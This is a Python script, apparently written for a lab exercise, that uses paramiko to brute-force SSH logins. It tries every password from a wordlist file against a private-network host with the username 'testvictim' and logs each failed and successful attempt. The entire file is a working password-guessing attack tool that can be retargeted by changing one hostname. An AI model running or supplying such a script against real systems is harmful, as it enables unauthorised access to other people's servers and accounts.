import paramiko
import time
import datetime

log = open("brute_log.txt","a")
log.write("New brute force run")

with open("passwords.txt", "r") as file:
  lines = file.readlines()

for line in lines:
  password = line.strip("\n")

  client = paramiko.SSHClient()
  #must include so set_missing_host_key_policy exception is not raised
  client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
  try:
    timeNow = datetime.datetime.now()
    log.write(f"\n{timeNow}\n")
    client.connect(
      hostname="192.168.100.4", 
      username="testvictim",
      password=password,
      #set to false to ensure only passwords are tested
      look_for_keys=False,
      allow_agent=False,
      #waits 5 seconds to connect
      timeout=5
      )
    print("Success, server connected\n")
    log.write(f"\n{password} is the right password\n")
    break
      
  except paramiko.AuthenticationException:
    print("failed, authentication rejected\n")
    log.write(f"\n{password} is not the right password \n")
    time.sleep(1)
  
  except paramiko.SSHException:
    print("Connection Error\n")
    log.write(f"\nThere was a connection error\n")

  finally:
    client.close()

log.close()